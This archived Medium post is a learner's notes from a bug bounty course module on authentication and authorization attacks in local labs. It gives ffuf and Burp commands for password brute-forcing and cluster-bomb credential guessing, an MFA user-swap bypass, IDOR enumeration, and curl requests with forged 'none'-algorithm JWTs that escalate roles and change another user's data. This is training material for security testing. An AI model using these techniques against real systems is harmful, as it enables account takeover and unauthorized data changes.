# Practical Bug Bounty — TCM Academy | Module 6

- **Source URL:** https://medium.com/@awabhassan/practical-bug-bounty-tcm-academy-module-6-9cab8d004034?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240719142059/https://medium.com/@awabhassan/practical-bug-bounty-tcm-academy-module-6-9cab8d004034
- **Fetched:** 2026-12-16
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6721 (id 6721)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Practical Bug Bounty — TCM Academy | Module 6

# Module 6 — Authorization Attacks

**1- Introduction to Authentication**


Authentication is a critical asset in applications. They’re interesting as well to hunt/research for. Authenticaion means your identity, you go to airport show your passport and then they allow you to go; this is authentication. Authorization means what you’re allowed to do. We will start to attack with bruteforce and login issues.

**2- Brute-force Attacks**


We start by brute-forcing attacks.

Steps:

- Instead of manually trying different passwords automate the process with burpsuite.
- Intercept the login request and send it to intruder.
- Highlight the password and click a button ADD on your right side.
- Add a password list in payload options. (use seclists: passwors | path /usr/share/wordlists/seclists/password/xato-net-10-million-passwords-10000.txt)
- Use an open-source tool for btrute forcing but first copy the intercepted login request to a file.
- Replace password in file with the word FUZZ and run the command below
- ffuf -request FILE\_NAME.txt -request-proto http -w /usr/share/wordlists/seclists/password/xato-net-10-million-passwords-10000.txt
- ffuf -request FILE\_NAME.txt -request-proto http -w /usr/share/wordlists/seclists/password/xato-net-10-million-passwords-10000.txt -fs 1814

**3- Attacking MFA**


In MFA, keep an eye on the code; lets say the code seems weak or even if not weak, think like is this code re-usable? does it expire?

Steps:

- Intercept the request.
- While sending the request simply remove previous user with another user and you might get logged-in.

**4- Authentication Challenge Walkthrough**


In this challenge, we have to brute-force and get logged-in. The interesting thing here is after 5 wrong login attempts, our account will be locked.

Steps:

- Intercept request and send it to intruder.
- Highlight what is after username like username=HIGHLIGHT and password=HIGHLIGHT
- Add both and choose cluster bomb attack.
- You will get logged in.
- Copy intercepted request to a file to use with ffuf.
- ffuf -request file.txt -request-proto http -mode clusterbomb -w /WORDLIST:FUZZUSER -w /WORDLIST:FUZZPASS
- ffuf -request req.txt -request-proto http -mode clusterbomb -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt:FUZZUSER -w passwords.txt:FUZZPASS -mr “Successfully”

**5- Introduction to Authorization**


A vertical access control will prevent a customer from accessing administrative controlls on an ecommerce websites to edit a product. A horizontal access control will prevent users from modiying other user’s detailals and data. A context dependent access allows access based on the application current state.

**6- IDOR**


Whenever we see something like /labs/e0x02.php?account=1000 in a url, the first thing we should try is to manipulate the url manually and using automated tools like burp or ffuf.

Steps (burp):

- Highlight the ID’s → send to intruder → add a list of password → start attack and analyse requests.

Steps (ffuf):

- ffuf -u ‘[http://localhost/labs/e0x02.php?account=FUZZ](http://localhost/labs/e0x02.php?account=FUZZ)' -w list.txt -mr ‘admin’

- As you can see we got three accounts starting from 1008 to 1014, verify these and in our case we got admin details.

**7- API**


Typically we send a request to API and we get data back in-return. So basically instead of the website returning HTML page etc. it just sends-back requested data. Applications will be communicating with API’s in background, so make sure it analyze your burpsuite history.

Steps:

- curl [https://catfact.ninja/breed](https://catfact.ninja/breed)
- curl — proxy [http://localhost:8080](http://localhost:8080) [https://catfact.ninja/breeds](https://catfact.ninja/breeds) -k
- curl -X PUT — proxy [http://localhost:8080](http://localhost:8080) [https://catfact.ninja/breeds](https://catfact.ninja/breeds) -k -d ‘{name:”cheese cat”}’
- curl -X POST -H “Content-Type: application/json” -d ‘{”username”: “jeremy”, “password”: “cheesecake”}’ [http://localhost/labs/api/login.php](http://localhost/labs/api/login.php)

- Decode the JWT token (First part is header, 2nd is content, third is signature)
- echo ‘eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0=’ | base64 -d

- Getting details by sending GET request.
- curl -X GET “[http://localhost/labs/api/account.php?token=JWT\_TOKEN”](http://localhost/labs/api/account.php?token=JWT_TOKEN%E2%80%9D)

- Posting and trying to modify data.
- curl -X PUT -H “Content-Type: application/json” -d ‘{“token”:”eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0=.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0=”,”username”: “jeremy”, “role”: “admin”,”bio”:”Was a Java dev, Now admin”}’ [http://localhost/labs/api/account.php](http://localhost/labs/api/account.php)
- Verifying the modified change
- curl -X GET “[http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0=.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0=](http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0%3D.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0%3D)"

Cmd:

- Account 1: curl -X GET “[http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0=.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0=](http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0%3D.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0%3D)"{“username”:”jeremy”,”role”:”staff”,”bio”:”Was a Java dev, Now admin”}
- Account 2: curl -X GET “[http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0=.eyJ1c2VyIjoiamVzc2FteSIsInJvbGUiOiJhZG1pbiJ9."](http://localhost/labs/api/account.php?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0%3D.eyJ1c2VyIjoiamVzc2FteSIsInJvbGUiOiJhZG1pbiJ9.%22){“username”:”jessamy”,”role”:”admin”,”bio”:”Security engineer.”}
- Changed jessamy bio using jerramy’s token/credentials: curl -X PUT -H “Content-Type: application/json” -d ‘{“token”:”eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0=.eyJ1c2VyIjoiamVyZW15Iiwicm9sZSI6InN0YWZmIn0=”,”username”: “jeremy”, “role”: “admin”,”bio”:”jessamy hacked lol!”}’ [http://localhost/labs/api/account.php](http://localhost/labs/api/account.php)

**8- Testing with Autorize**


Cmd:

- curl -X PUT — proxy [localhost:8080](http://localhost:8080) “Content-Type: application/json” -b “session=JWT\_TOKEN” -d ‘{”username”:”jeremy”,”bio”:”new bio”}’ [http://localhost/labs/api/v2/account2.php](http://localhost/labs/api/v2/account2.php)
